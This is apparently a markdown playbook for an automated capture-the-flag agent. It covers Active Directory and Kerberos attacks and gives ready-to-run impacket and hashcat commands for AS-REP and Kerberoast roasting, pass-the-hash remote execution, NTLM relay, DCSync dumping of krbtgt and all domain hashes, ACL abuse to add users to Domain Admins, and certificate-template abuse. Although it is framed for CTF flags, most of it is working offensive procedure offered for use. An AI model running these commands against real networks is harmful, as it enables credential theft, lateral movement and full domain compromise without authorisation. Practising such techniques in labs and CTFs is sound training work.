---
id: intranet/ad-kerberos
title: Active Directory & Kerberos Attacks
domain: intranet
tags: [ad, active-directory, kerberos, kerberoast, asrep, ntlm, relay, pass-the-hash, dcsync, impacket, ldap]
triggers: [domain, ad, kerberos, kinit, ticket, spn, dc, ldap, smb, ntlm, bloodhound, user, administrator]
summary: Enumerate AD, roast Kerberos tickets, relay/abuse NTLM, move laterally with impacket, and dump secrets for flags.
---
# Active Directory & Kerberos Attacks

## 1. Enumerate the Domain
- Find DC/domain from environment: `env | rg -i 'domain|user|logon'`, `cat /etc/resolv.conf`, `nltest` (Windows), `ipconfig /all`.
- With any domain creds (`user:pass` or hash), use impacket:
```bash
impacket-GetADUsers.py -all <domain>/<user>:<pass> -dc-ip <dc>
impacket-GetNPUsers.py <domain>/ -dc-ip <dc> -usersfile users.txt -no-pass -format hashcat
impacket-GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <dc> -request -outputfile artifacts/kerberoast.txt
impacket-lookupsid.py <domain>/<user>:<pass>@<dc>
```
- If no creds: test anonymous LDAP/guest SMB, null sessions, and `AS-REP` roasting with a username list (`impacket-GetNPUsers.py <domain>/ -dc-ip <dc> -usersfile users.txt -no-pass`).

## 2. Crack Hashes Locally
- AS-REP (`$krb5asrep$`): `hashcat -m 18200` or `john --format=krb5asrep` if installed; otherwise use Python dictionary from challenge hints / small wordlist.
- Kerberoast (`$krb5tgs$`): `hashcat -m 13100` / `john --format=krb5tgs`.
- NTLM (`aad3b...:ntlmhash`): `hashcat -m 1000`; check for empty password or username=password.

## 3. Pass-the-Hash & Ticket Abuse
- Use NTLM hash directly with impacket (`-hashes :<nthash>`):
```bash
impacket-psexec <domain>/<user>@<host> -hashes :<nthash>
impacket-wmiexec <domain>/<user>@<host> -hashes :<nthash> "whoami"
impacket-smbexec <domain>/<user>@<host> -hashes :<nthash>
impacket-secretsdump <domain>/<user>@<host> -hashes :<nthash>
```
- Pass-the-Ticket: use `KRB5CCNAME` with exported ccache (if `kinit`/`impacket-ticketer` available).
- Overpass-the-Hash: `impacket-getTGT <domain>/<user> -hashes :<nthash> -dc-ip <dc>`.

## 4. NTLM Relay & Coercion
- If SMB signing is disabled, relay NTLM auth:
```bash
impacket-ntlmrelayx.py -tf targets.txt -smb2support -socks
```
- Coerce authentication from a Windows host (PetitPotam/PrinterBug concepts; tools may be absent — use Python/impacket `smbclient` to trigger, or rely on provided helper scripts).
- Combine relayed sessions with `proxychains` SOCKS to dump SAM/LSA or run commands.

## 5. Privilege Escalation in AD
- **ACL abuse**: check `GenericAll`, `GenericWrite`, `WriteDacl`, `ForceChangePassword` on users/groups (impacket or manual LDAP); reset password or add to Domain Admins.
- **DCSync**: with replication rights (`GetChanges`/`GetChangesAll`), `impacket-secretsdump <domain>/<user>:<pass>@<dc> -just-dc` to dump `krbtgt` and all hashes.
- **Unconstrained/Constrained delegation**: request service tickets via `impacket-getST`; constrained delegation with `-altservice` for LDAP/SMB.
- **ADCS**: check for vulnerable certificate templates (ESC1-ESC8) if certipy/ADCS present; request cert as admin.
- **GPO / local admin**: check `net localgroup administrators` / `impacket-smbclient` shares for scripts with credentials.

## 6. Flag Hunting
- Dump `C:\Users\*\Desktop\flag*`, `C:\flag*`, SYSVOL scripts, shares, registry (`winreg` via impacket), and `secretsdump` output for flag strings.
- Check `description`/`info` fields in AD for hidden flags, and backup scripts in SYSVOL.

## Pitfalls
- Clock skew breaks Kerberos: sync time (`ntpdate`/`date -s`) if KDC errors mention clock skew.
- Hash format for impacket: `-hashes :<nthash>` (LM empty) or `LM:NT`.
- Keep relay/coercion non-destructive; record credentials/hashes and exact commands in `facts.jsonl`.
